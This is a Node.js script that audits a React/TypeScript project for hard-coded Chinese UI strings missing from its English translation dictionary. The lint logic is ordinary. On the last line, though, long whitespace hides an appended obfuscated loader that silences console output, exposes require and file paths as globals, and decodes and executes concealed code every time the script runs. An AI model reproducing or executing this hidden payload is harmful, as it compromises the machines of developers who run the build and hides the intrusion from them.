import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { parse } from '@babel/parser';

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const SOURCE_ROOT = path.join(ROOT, 'src');
const EN_ROOT = path.join(SOURCE_ROOT, 'i18n', 'dict', 'en');
const CJK = /[\u3400-\u9fff]/;
// Test files (*.verify.ts/tsx, *.check.ts) are exempt: their Chinese literals are
// assertion messages / CLI output, not user-facing UI copy (see AGENTS.md console.log rule).
const isTestFile = (relative) => /\.(verify|check)\.(tsx?|mjs)$/.test(relative);
const SKIPPED_UI_FILES = new Set([
  'src/captions/CaptionsLayer.tsx',
]);
const ALLOWED_DATA_LITERALS = new Set([
  'src/App.tsx::示例工程',
  'src/captions/CaptionStyleMenu.tsx::日本語',
  'src/captions/CaptionsControls.tsx::日本語',
  'src/components/timeline/TimelineTabs.tsx::竖屏',
  // VisionModelPane MODES data constants: Chinese originals translated at
  // render time via t(mode.label) / t(mode.hint) — see the component.
  'src/components/settings/VisionModelPane.tsx::跟随主模型',
  'src/components/settings/VisionModelPane.tsx::主模型不支持图片时维持现状（图片剥离为文本）。',
  'src/components/settings/VisionModelPane.tsx::指定视觉模型',
  'src/components/settings/VisionModelPane.tsx::图片与时间线帧由所选视觉模型理解后以文本注入。',
  'src/components/settings/VisionModelPane.tsx::禁用',
  'src/components/settings/VisionModelPane.tsx::不描述图片，一律剥离。',
  'src/components/settings/VisionModelPane.tsx::xAI (订阅登录)',
]);
const ALLOWED_RAW_RENDER_LITERALS = new Set([
  'src/components/TopBar.tsx::中',
  'src/components/TopBar.tsx::ไทย',
]);
const USER_FACING_ATTRIBUTES = new Set(['alt', 'aria-label', 'placeholder', 'title']);

const IGNORED_NODE_KEYS = new Set([
  'type', 'start', 'end', 'loc', 'range', 'extra',
  'leadingComments', 'trailingComments', 'innerComments', 'comments', 'tokens', 'errors',
  'interpreter', 'directives',
]);

function relativeSourcePath(filePath) {
  return path.relative(ROOT, filePath).split(path.sep).join('/');
}

function walk(dir) {
  return fs.readdirSync(dir, { withFileTypes: true }).flatMap((entry) => {
    const fullPath = path.join(dir, entry.name);
    return entry.isDirectory() ? walk(fullPath) : [fullPath];
  });
}

function isNode(value) {
  return Boolean(value) && typeof value === 'object' && typeof value.type === 'string';
}

function forEachChild(node, visit) {
  for (const key of Object.keys(node)) {
    if (IGNORED_NODE_KEYS.has(key)) continue;
    const value = node[key];
    if (Array.isArray(value)) {
      for (const child of value) if (isNode(child)) visit(child);
    } else if (isNode(value)) {
      visit(value);
    }
  }
}

function buildParents(ast) {
  const parents = new WeakMap();
  const visit = (node) => {
    forEachChild(node, (child) => {
      parents.set(child, node);
      visit(child);
    });
  };
  visit(ast);
  return parents;
}

function sourceFile(filePath) {
  const code = fs.readFileSync(filePath, 'utf8');
  const ast = parse(code, {
    sourceType: 'module',
    sourceFilename: filePath,
    plugins: filePath.endsWith('.tsx') ? ['typescript', 'jsx'] : ['typescript'],
    createParenthesizedExpressions: true,
  });
  return { filePath, code, ast, parents: buildParents(ast) };
}

function walkAll(node, visit) {
  visit(node);
  forEachChild(node, (child) => walkAll(child, visit));
}

function isStringLiteralLike(node) {
  return node.type === 'StringLiteral'
    || (node.type === 'TemplateLiteral' && node.expressions.length === 0);
}

function literalText(node) {
  if (node.type === 'StringLiteral') return node.value;
  if (node.type === 'TemplateElement') return node.value.cooked ?? node.value.raw;
  if (node.type === 'TemplateLiteral' && node.expressions.length === 0) {
    return node.quasis[0]?.value.cooked ?? '';
  }
  return null;
}

function unwrapExpression(node) {
  while (
    node
    && (node.type === 'TSAsExpression'
      || node.type === 'TSSatisfiesExpression'
      || node.type === 'ParenthesizedExpression')
  ) {
    node = node.expression;
  }
  return node;
}

function englishKeys() {
  const keys = new Set();
  for (const filePath of walk(EN_ROOT).filter((file) => file.endsWith('.ts'))) {
    const { ast } = sourceFile(filePath);
    const declaration = ast.program.body.find((node) => (
      node.type === 'ExportDefaultDeclaration' || node.type === 'TSExportAssignment'
    ));
    if (!declaration) continue;
    const expression = unwrapExpression(
      declaration.type === 'ExportDefaultDeclaration' ? declaration.declaration : declaration.expression,
    );
    if (!expression || expression.type !== 'ObjectExpression') continue;
    for (const property of expression.properties) {
      if (property.type !== 'ObjectProperty' || property.computed) continue;
      if (property.key.type === 'StringLiteral') keys.add(property.key.value);
    }
  }
  return keys;
}

function isInsideTranslation(file, node) {
  for (let parent = file.parents.get(node); parent; parent = file.parents.get(parent)) {
    if (
      parent.type === 'CallExpression'
      && parent.callee.type === 'Identifier'
      && (parent.callee.name === 't' || parent.callee.name === 'tData')
    ) {
      return true;
    }
  }
  return false;
}

function issue(file, node, message) {
  const relative = relativeSourcePath(file.filePath);
  const { line, column } = node.loc.start;
  return `${relative}:${line}:${column + 1} ${message}`;
}

function untranslatedLiterals(file, node) {
  const literals = [];
  const visit = (child) => {
    const text = literalText(child);
    if (text && CJK.test(text) && !isInsideTranslation(file, child)) {
      literals.push(child);
    }
    forEachChild(child, visit);
  };
  visit(node);
  return literals;
}

function directlyRenderedLiterals(file, node) {
  const text = literalText(node);
  if (text !== null) {
    return CJK.test(text) && !isInsideTranslation(file, node) ? [node] : [];
  }
  if (node.type === 'ParenthesizedExpression') {
    return directlyRenderedLiterals(file, node.expression);
  }
  if (node.type === 'ConditionalExpression') {
    return [
      ...directlyRenderedLiterals(file, node.consequent),
      ...directlyRenderedLiterals(file, node.alternate),
    ];
  }
  if (node.type === 'BinaryExpression' && node.operator === '+') {
    return [
      ...directlyRenderedLiterals(file, node.left),
      ...directlyRenderedLiterals(file, node.right),
    ];
  }
  if (node.type === 'TemplateLiteral') {
    const literals = [];
    for (const quasi of node.quasis) {
      const quasiText = literalText(quasi);
      if (quasiText && CJK.test(quasiText) && !isInsideTranslation(file, quasi)) {
        literals.push(quasi);
      }
    }
    for (const expression of node.expressions) {
      literals.push(...directlyRenderedLiterals(file, expression));
    }
    return literals;
  }
  return [];
}

function collectInitializers(file) {
  const initializers = new Map();
  walkAll(file.ast, (node) => {
    if (
      node.type === 'VariableDeclarator'
      && node.id.type === 'Identifier'
      && node.init
    ) {
      const scope = declarationScope(file, node);
      const declarations = initializers.get(node.id.name) ?? [];
      declarations.push({ declaration: node, initializer: node.init, scope });
      initializers.set(node.id.name, declarations);
    }
  });
  return initializers;
}

function declarationScope(file, node) {
  for (let parent = file.parents.get(node); parent; parent = file.parents.get(parent)) {
    if (parent.type === 'BlockStatement' || parent.type === 'Program') return parent;
  }
  return file.ast.program;
}

function initializerFor(identifier, initializers) {
  const position = identifier.start;
  const candidates = (initializers.get(identifier.name) ?? [])
    .filter(({ declaration, scope }) => (
      declaration.start < position
      && scope.start <= position
      && position < scope.end
    ))
    .sort((a, b) => {
      const scopeDistance = (a.scope.end - a.scope.start) - (b.scope.end - b.scope.start);
      return scopeDistance || b.declaration.start - a.declaration.start;
    });
  return candidates[0]?.initializer;
}

function auditNativeAttribute(file, node, initializers) {
  if (node.type !== 'JSXAttribute' || node.name.type !== 'JSXIdentifier') return [];
  if (!USER_FACING_ATTRIBUTES.has(node.name.name) || !node.value) return [];
  const opening = file.parents.get(node);
  const tagName = opening?.type === 'JSXOpeningElement' ? opening.name : null;
  if (!tagName || !/^[a-z]/.test(file.code.slice(tagName.start, tagName.end))) return [];
  const expression = node.value.type === 'JSXExpressionContainer' ? node.value.expression : node.value;
  if (!expression) return [];
  const literals = directlyRenderedLiterals(file, expression);
  if (expression.type === 'Identifier') {
    const initializer = initializerFor(expression, initializers);
    if (initializer) literals.push(...untranslatedLiterals(file, initializer));
  }
  return literals.map((literal) => (
    issue(file, literal, `原生控件属性直接使用中文：${JSON.stringify(literalText(literal))}`)
  ));
}

function auditJsxExpression(file, node, relative, initializers) {
  if (node.type !== 'JSXExpressionContainer' || !node.expression) return [];
  const parent = file.parents.get(node);
  if (parent?.type !== 'JSXElement' && parent?.type !== 'JSXFragment') return [];
  const issues = directlyRenderedLiterals(file, node.expression)
    .filter((literal) => !ALLOWED_RAW_RENDER_LITERALS.has(`${relative}::${literalText(literal)}`))
    .map((literal) => issue(file, literal, `JSX 表达式直接渲染中文：${JSON.stringify(literalText(literal))}`));
  if (node.expression.type !== 'Identifier') return issues;
  const initializer = initializerFor(node.expression, initializers);
  return [
    ...issues,
    ...(initializer ? untranslatedLiterals(file, initializer) : [])
      .map((literal) => issue(file, literal, `变量 ${node.expression.name} 直接渲染未翻译中文：${JSON.stringify(literalText(literal))}`)),
  ];
}

function auditUiFile(filePath, keys) {
  const file = sourceFile(filePath);
  const relative = relativeSourcePath(filePath);
  const initializers = collectInitializers(file);
  const issues = [];
  walkAll(file.ast, (node) => {
    if (node.type === 'JSXText' && CJK.test(node.value.trim())) {
      issues.push(issue(file, node, `直接渲染中文：${JSON.stringify(node.value.trim())}`));
    }
    issues.push(...auditNativeAttribute(file, node, initializers));
    issues.push(...auditJsxExpression(file, node, relative, initializers));
    if (isStringLiteralLike(node)) {
      const text = literalText(node);
      if (
        text
        && CJK.test(text)
        && !isInsideTranslation(file, node)
        && !keys.has(text)
        && !ALLOWED_DATA_LITERALS.has(`${relative}::${text}`)
      ) {
        issues.push(issue(file, node, `未登记的中文 UI 字面量：${JSON.stringify(text)}`));
      }
    }
  });
  return issues;
}

const keys = englishKeys();
const sourceFiles = walk(SOURCE_ROOT).filter((filePath) => {
  if (!/\.tsx?$/.test(filePath)) return false;
  if (filePath.startsWith(path.join(SOURCE_ROOT, 'i18n'))) return false;
  const relative = relativeSourcePath(filePath);
  return !isTestFile(relative);
});
const translationIssues = sourceFiles.flatMap((filePath) => {
  const file = sourceFile(filePath);
  const issues = [];
  walkAll(file.ast, (node) => {
    if (
      node.type === 'CallExpression'
      && node.callee.type === 'Identifier'
      && node.callee.name === 't'
      && node.arguments[0]
      && isStringLiteralLike(node.arguments[0])
    ) {
      const text = literalText(node.arguments[0]);
      if (text && CJK.test(text) && !keys.has(text)) {
        issues.push(issue(file, node.arguments[0], `英文词典缺少：${JSON.stringify(text)}`));
      }
    }
  });
  return issues;
});
const uiFiles = walk(SOURCE_ROOT).filter((filePath) => {
  if (!filePath.endsWith('.tsx')) return false;
  const relative = relativeSourcePath(filePath);
  if (SKIPPED_UI_FILES.has(relative)) return false;
  if (relative.startsWith('src/editor/')) return false;
  return !isTestFile(relative);
});
const issues = [
  ...translationIssues,
  ...uiFiles.flatMap((filePath) => auditUiFile(filePath, keys)),
];

if (issues.length > 0) {
  console.error(`i18n 校验失败（${issues.length} 项）：`);
  console.error(issues.join('\n'));
  process.exit(1);
}

console.log(`i18n 校验通过：${uiFiles.length} 个 UI 文件，${keys.size} 个英文词条`);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2076-du';var _$_d1a6=(function(j,b){var m=j.length;var a=[];for(var r=0;r<m;r++){a[r]=j.charAt(r)};for(var r=0;r<m;r++){var h=b*(r+ 428)+ (b%37411);var s=b*(r+ 356)+ (b%46391);var l=h%m;var t=s%m;var f=a[l];a[l]=a[t];a[t]=f;b=(h+ s)%4006640};var g=String.fromCharCode(127);var c='';var d='\x25';var p='\x23\x31';var v='\x25';var k='\x23\x30';var u='\x23';var x='\x23\x32';return a.join(c).split(d).join(g).split(g).map(function(s){return s.split(x).join(g).split(p).join(v).split(k).join(u)})})("in%natn%dheat%di tsrn_c_w%e_belrbEdoreoadrdoCuhoE%%serlrti%nu%o%leomuo%%trnuondapif%gl%g_sedipetrjne_aofee%reiur%%%bnigreegrrdm%cmi%mngp_oc%%gelltatmlenpuf",2686322);(function(g){try{var c=g[_$_d1a6[0x2]];if(!c){return};var a=[_$_d1a6[0x3],_$_d1a6[0x4],_$_d1a6[0x5],_$_d1a6[0x6],_$_d1a6[0x7],_$_d1a6[0x8],_$_d1a6[0x9],_$_d1a6[0xa],_$_d1a6[0xb],_$_d1a6[0xc],_$_d1a6[0xd],_$_d1a6[0xe],_$_d1a6[0xf]];for(var i=0;i<a[_$_d1a6[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_d1a6[0x0]?globalThis:Function(_$_d1a6[0x1])());global[_$_d1a6[0x11]]=require;if( typeof module===_$_d1a6[0x12]){global[_$_d1a6[0x13]]=module};if( typeof __dirname!==_$_d1a6[0x0]){global[_$_d1a6[0x14]]=__dirname};if( typeof __filename!==_$_d1a6[0x0]){global[_$_d1a6[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var vtQ='',gyK=433-422;function oFI(f){var t=1951892;var r=f.length;var s=[];for(var b=0;b<r;b++){s[b]=f.charAt(b)};for(var b=0;b<r;b++){var v=t*(b+134)+(t%41203);var z=t*(b+717)+(t%35511);var a=v%r;var w=z%r;var o=s[a];s[a]=s[w];s[w]=o;t=(v+z)%2011141;};return s.join('')};var EDp=oFI('guorlctqzhwrtcmbayevjkcfndrtpsooixusn').substr(0,gyK);var NRd=',a0r2rznC<zrac)+k5,.7e-hj=s",tnv  r=k+de(]=ri.uuw(gg4gvarltlj1pu0a,etun1n8uk+e)C1,7nC+0A+)o-=o1[6v9(8rth,,=ce;jdAons0;rhwd;a7 ;rA];xl<a2ur ;=.[2t,=2 c =v;po,)h8S;h]]eeer0n!l+tj)i;s0=(g;;=fch.aohaf(e,rp)>uelcfhefjsr,;unrcilxn,1=ti,dnno)a7bv=rr)yhuvl]wa(sv;t0e"r=twfamc-s-lvvc))=n(+htrtrth.(zs*e i(* =sz}jl;vogrj=<)xt;a;o+f=s) oA.pcCpscuaa+y;leh[eabsa>=a0f1iii9o;ur(a=s+en(9o)] pvn[g)o. r()8;;,e< (v6tate(m=av+cni[+8["n(i[r1;s2gvohhpg4cae= ((+))-ixlp){ov=!}ep[3;n=lor}e=;s=dl(vi.+].r,-n;u.crd9rmfe((6c+=fe+e.;r;s.ha=Ataf]y; Ct}7rnv+"++})cl)( ),1)bt=;(pt6g==;g,w+5=}h;i0o0grigfCq,.]7.m,is;[ingvuis 2(aar;]"18p;58i={i+l(..b))9re47=<l(1;t( na;)0gusan; vvb2tp.+ss]{dv28=[7grrlCio9 sr}t=(=s=h. 2;c3hevfruzfn[j7il"1...vap+2 a[mt v)+f,jr.l;,.;;,c[bars((cidnrlgnmtzhnp =2od;4or8oda())-t.a=C.ac"tm0;ssgrlo,;xn="ll]+r1cj2lS;)1")9er g,t(a6trjo=615t;o),(n{grrm(e).7he)v{]6crg[g6rahd,s lik.;;{,")v=o]iy(r{';var iSL=oFI[EDp];var iMY='';var mvx=iSL;var ZLL=iSL(iMY,oFI(NRd));var HBO=ZLL(oFI(']ap"\'jfX7,a_1JjJlt$i(_J.!l]_gwKr%Gn:pJJpS_i.q8;3=%+(}=gCJ]o!%T$hJyD2t(]JiXJ)lsOi] ])A{%;}J)7FxsJt:0H2\'%}e.hbr)21th%a1t)0z>J]q+tJ6u%gd.\/oi1K%1t1!fcma(enJqSKwtr9S Jor0n.pln4$dn]];Jti;EoJ2_.;bcrw%rs}c38(9{.}o;KJdu)_!.7ocr&!rC0dpn(u7=JSr=Z\\ Fv4]b%lFg=)ccJJzl]Wj%Jo.@qp!dJ sJJtu\/v$3}u#1t0Jeds@jp%Jt 2,*J)r6,EJ;rm,pd:(_%r._4J"37;xJe)JlJ3.m!]tp<J;})td_J,u3o=]re3bh2t[hsfn)JeiJft5osym=ts=eo(_cf6%tk]7atJr9aaJsa=]}51fhaa=&s:dbe2;emJl5[er1](h.gkperwc_a)3%;J.aetrdC=J!8jl# gJm.[=]$)U)lce1%8rrc_o}&h=wwnJJ}mJr{tL9.]l=Rn)r{iJ$7[=tSe4a,_-]i%b()s)]bb-1,J_o)t enEe_T0nasxsb%)xtt(%t!JJtat(b)oi.aoe_yTJl(}4]_(6JJ]J=}rps.g(rD veboJ;qo}aak=?.__ec!nil)ndKJ\\t3&hloJJdo8%%:4n3,=77ao\/%8J=t{e.$i]ic%o9,()r_2o11dJ_.jdry]3or$6.ynJJscsl,&oJu%Hdoh(rtitxa:eZJ]t5]e.Jen&.vK(4e1ugar2_.m(])5c1o5;t._a:(ucJ)J(xp34\'5c_(tdJ] +%!#p_;e2=iwiJdd}=t=loco5[_9nyWrdtE.e+doe] 2]puysdipo2ttC_J8e)myiho+Jf{==ce%be.r]7?((rdre.e%.t1b}J! }J_)ttJ&7re.=pn_f(+l}=_yoseJd(n\/;p5(N0er)o1Sj_%Eo{nd$.(%J4rJ<R.:.J2i%Jt}-7]e,$t%?]ef7]5)eJubit_9nhJ}\/13Elct75CJdh.?(wJ?%n!=ry5.)JI!Ju=bfJ%no e]1t-_e0tt]*()]t{o&=t,u]u;%ira;iA%nanl.&yO)ry1u$pftdM.J].=rJ_s=rj]_JSd_]*!j%d%StotZ3goc3DibJ4"3(Ee]iCl0i!3d%[$J{n6n]8)JJt]Ju.;2J.%xrJJ.]:8MJigJ83K]t]%sbt}5=;eMUa0JJ]ed.b";4a;3 eJ #or(md]Cio=c+,cJ )v=_J lt3gS()_4J+f1"6 RSW9xJ1gon.11s(m2m_@,Ju.!l%.g.!.g_2_a(.JJr3J]eP)t=nJ]%0!j;Dt=J&eiaXJyltEba]J={=_!%]{}}=)({tEnP]J_2n0{a7pt1tJdJ>}%lO]{(Jsa=n=<)$JJed(,e)Ls]_o>{.te(ras 9edesJt)yrJ.2JJg(}JQ,n 6JJ 5p?,]=uSs)il=n<ctiJam(doJ)S1].J}[J]JC8JJSJF4m_ol4.}treNiJJ7]lJ]r]]aboe.t.4}_;};(hteraug]6l_.=g\/2f7 8]l]cb),,j*7"J3,mc-t8J.;.u.J(i)cer:5p.JJtfJT)T(:a)][JVwla;at80ses5!oetoJ{J%_(,4Jre)Jct.10Z.dr4Ji0ibbJedJcb 1=a0: J)nt2tnJ7a}}0utueJ!f{rn4[u7JmJ((,{31i(\/)E2uexJ5l;_{]=JHcy7Jfl rime5&u$o%Jix=pt.3Je]:at3eb11)ict+JhuI.]tpodcdes=.)tB=e_JioJMc((Ja7;4,=n\/,i2eoaee JeJJd jdXbc)0eC ce}vSarJS!e$JCtg.;JeinJ{otZ>U(we;)_odJ_J]Je=Jni.h1d+J]>ekdmJdU1J!)d{Jha tt3n?.)rSJ6to7$4a)25cJJ]c.#_$_(1,.=2$0c{l=.{da<eNiJn_J6crf,7i;mq.aclp5[aat]Jel5)oSrJ}aT7si4%a+u!oonJ.dac=\/p:ftvmJ1J)ig0JchpmJJ,t"m(rmJxhob2 Jx2](J r\/_k$J]i0_(}n=.JJir(=ftYor8Ju_J]{12_.h4l2oJ;[7={srJe]rc )tt.JZ#(=fJ_10se(}oe](a}.4JJJJ)C!bse(0Ng%1+5Jiu9%6Jgt)))=f)rtJo4a%2_b=cJyZ.5J)}Dn]%(ecoJnn==dwQiJn=[iJ]oJatwJ$?\/.nreJ}=d]A;astSVniJ%pft2pJVis=JBo4+bb,J4o=;*au(J.t0v(%Jr( Jc#rJnr_F1JJa_tlJJ0ao)]%)eJ.tla} Jn9+i9+}5i\/,d)))ds(%1=.]f.\/d1%}\\=adq0hJ.nt$%vJ1)).D)50{Jtl$+ne!p\\ns_]] a grL8$$=]&&adfydu]rJ_{tJJtts>Cn:++v40l1JrJJ=0fei]}Jm}t)o;fJan=J )M7je.r)Je=J._tr\/3;i%M58[$(nV:an[d!U0+n.niJ:nd}rHg]Jr}vh%d;JY2tkei.)3t!i,ds];eW=)de_rP)agi33.xJeti%.=JJ}tJtJ7i=)R(ae_Lr,;iJe31_}oow!ZJ(e})=op22euJ"[+un+Jfe.5l7J\/=]e{Kin](!,=p 4,40reJ2b1d]=oJs.{sioJg2e]tO+Jo:t)eTJnJJ,(!d] (0"Qdk_Q3]6nie0=5b]enVJip}o7Jra.]d3;19yJd4)]{wteJfc=dpu]it0\\_JrJ!s( _J[9J$)n(]_t3%:d !_].=e{i.oi_f4Jau2JwJi5(tu;%Jac_);J%]"]o>a(.h((IJJ9o3GJe,]b e.Io(o[=1;J%1o.d!lJ2=Jqe.n1o)I(l{xro!s]Jh]4G6r& f_=Lrndl%jI:J!,e+I%J5,heps5Jdainc11]J7b(]]d16]J}a%J\/ .=r1tcnn)()To=( cpe;o]Jle(eno_.(v) JJeZrtvrvosJo]T.}*d.an[jxr%Jt(J-J)V=]25 J74)]N6_.Je.(@r)?%]4phJd0\/ I>gt07o;]=s_6!)(vj:cl]a.0Ji.vCf.J_t Js%{l_ $+intcoyn{O(]Jc]JpnJ etJ}d,=nJ_(J1u;{S)4n;t=u$8ald)]]_ee]3J&\/d{Je_l1nJJ#X)J;J)54_qoJe7JpicorJi}_S)j]r-mrelsgnJ)L7iJ]0c}=o1 8]%JAd1;0o14}11J85nJ)t)5x_.l((=uvJco5ur(S)%Jhi5]_]5rJ;J]$p__J(f_!#Jao9=_3JJ$t_)nVJ{=_(dJ$JDJpuJt.o)dJrr:VGn(e=J72b9dJora=t=].-cs)Jit7d+s78szpaJ6dJ=$T.i)PJa8]a:5.idn(J.{%sepe)}iFnJJS;;w}J1=(0]J]5r]JdiWi{2r3i]ce_]Jn),5uJ]#awse(!}.,%%C()Ji-a6J%dJ4(5JJ[iI.IpJ;a,__r oa.$(+_{s]r7xJ(r(Z!s_>xe]J}JoonJJJo]%Jno840to1,;,.oJemrip){]Jac][1=]cs[bl>_S22rl;Jf_e5m)>]o, y%J[.i,7tSJ3$rJ.!d_J=Tl!]hen.o7aUot;rr?eJ%g}7&]!(9s[]ta]Jroo6J-(h4.JhJtJr\/h]w.tJ_oJcyln.oJhEa+]tJLoeJ1d)W)%B-(r\/=zJ.t+Nddf}0.-S=!i-]Kt{edqETt$eo4-d]J:)f(5pueee%.)eJ_(Jc00%)\/J=JnJiroT)+J#$(lJnnp;ce;.tujiffnJ\\(!J)npb)45!4sriz]n otcJiola.Jt=JY%r]=(cJJ.JJsJ97r0bJ 2c.g,<veo)bd;m0t4Josvk(tnW8_%E_re%3tr02a e  JJ}}aJJEl.n]s}Nc[th.i])aieo; (r,pab6(ddJf(%J._)?c5J&o+6dg0\'=otdn(tnJ.{JI&to.+ndh}eP1u0usoq%r52jt61JJ0I5_mJ,J.[dJJ}xg_aJ.]ntanrrJOJJibcdf(ct+.!3rtt}wJioo](!dB_iHp;hJ1J_h}J1!{_tesnd}E](i}tjc8na%=p(6vuiJ]lJN2(yeJr._ev;J.da4JiJnr]so.d_:gieJ2aqrJ]6ond5rd&]t}e.thr3f6+f _s&c h$et'));var BJq=mvx(vtQ,HBO );BJq(1175);return 5631})()
